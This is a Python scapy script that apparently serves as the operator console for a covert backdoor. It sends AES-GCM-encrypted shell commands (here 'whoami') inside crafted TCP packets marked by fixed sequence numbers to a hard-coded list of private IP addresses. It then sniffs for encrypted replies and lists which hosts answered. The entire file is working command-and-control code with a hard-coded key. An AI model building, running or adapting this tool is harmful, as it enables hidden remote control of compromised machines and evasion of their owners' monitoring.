from scapy.all import *
import threading
import sys
from time import sleep

from cryptography.hazmat.primitives.ciphers.aead import AESGCM

SECRET_KEY = b'38bbbb78a3c265fb8e1215bebeff1121'  # Change this in production!
aesgcm = AESGCM(SECRET_KEY)
NONCE_SIZE = 12

# Track which IPs responded
responded_ips = set()
all_target_ips = set()

# Gets list of interfaces with active ip
def get_active_interfaces():
    active_interfaces = []

    for iface in get_if_list():
        ip = get_if_addr(iface)
        if ip and ip != '0.0.0.0':
            active_interfaces.append(iface)

    return active_interfaces

# Encrypts message
def encrypt_message(message):
    nonce = os.urandom(NONCE_SIZE)
    encrypted = aesgcm.encrypt(nonce, message.encode(), None)
    return nonce + encrypted

# Decrypts message
# this is AES GCM so it's authenticated as well
def decrypt_message(encrypted_data):
    if len(encrypted_data) < NONCE_SIZE:
        raise ValueError("Message too short")

    nonce = encrypted_data[:NONCE_SIZE]
    ciphertext = encrypted_data[NONCE_SIZE:]

    try:
        decrypted = aesgcm.decrypt(nonce, ciphertext, None)
        return decrypted.decode()
    except:
        raise ValueError("Authentication failed")


def packet_handler(packet, ips):
    # Fixed seq and ack just reduce number of packets we have to parse
    if IP in packet and packet[IP].dst in ips and TCP in packet and packet[TCP].seq == 67 and packet[TCP].ack == 67 and Raw in packet:
        try:
            msg = decrypt_message(packet[Raw].load) # decrypt message - command after being run
            src_ip = packet[IP].src
            if src_ip in all_target_ips:
                responded_ips.add(src_ip)
                print(f"✓ {src_ip} responded: {msg.strip()}")
        except:
            pass

def start_sniffing(ips):
    # Listen on all interfaces for tcp packets
    sniff(filter="tcp", prn=lambda packet: packet_handler(packet, ips), store=0, iface=get_active_interfaces())


def send_command(payload, target_ip):
    ip = IP(dst=target_ip)
    tcp = TCP(dport=random.randint(1, 2**16-1), sport=random.randint(1, 2**16-1), seq=67, ack=67) # Ports don't matter - set them to whatever
    packet = ip/tcp/encrypt_message(payload) # Craft the packet with an encrypted payload
    send(packet, verbose=0)

def generate_target_ips():
    """Generate all target IP addresses based on the specified ranges"""
    target_ips = []
    
    # 10.0.[1:3].13
    for i in range(1, 4):
        target_ips.append(f"10.0.{i}.13")
    
    # 192.168.[1:3].10, 192.168.[1:3].11, 192.168.[1:3].12
    for network_third in range(1, 4):
        for host_fourth in [10, 11, 12]:
            target_ips.append(f"192.168.{network_third}.{host_fourth}")
    
    return target_ips

def print_results():
    """Print final results showing which IPs responded and which didn't"""
    print("\n" + "="*50)
    print("SCAN RESULTS:")
    print("="*50)
    
    responsive_ips = sorted(responded_ips)
    non_responsive_ips = sorted(all_target_ips - responded_ips)
    
    print(f"\n✓ RESPONSIVE IPs ({len(responsive_ips)}):")
    for ip in responsive_ips:
        print(f"  {ip}")
    
    print(f"\n✗ NON-RESPONSIVE IPs ({len(non_responsive_ips)}):")
    for ip in non_responsive_ips:
        print(f"  {ip}")
    
    print(f"\nSummary: {len(responsive_ips)}/{len(all_target_ips)} IPs responded")

def main():
    # Generate all target IPs
    target_ips = generate_target_ips()
    all_target_ips.update(target_ips)
    
    print(f"Scanning {len(target_ips)} IP addresses...")
    print("Waiting 10 seconds for responses...")
    
    # get local ips so that we only parse packets that are ours
    local_ips = []
    for iface in get_if_list():
        ip = get_if_addr(iface)
        if ip != '0.0.0.0':
            local_ips.append(ip)

    thread = threading.Thread(target=lambda: start_sniffing(local_ips), daemon=True)
    thread.start()

    # Send whoami command to all target IPs
    for target_ip in target_ips:
        try:
            send_command("whoami", target_ip)
            sleep(0.01)  # Very small delay between sends
        except Exception as e:
            print(f"Error sending to {target_ip}: {e}")

    # Wait for responses
    sleep(10)
    
    # Print final results
    print_results()
    exit(0)

if __name__ == '__main__':
    main()
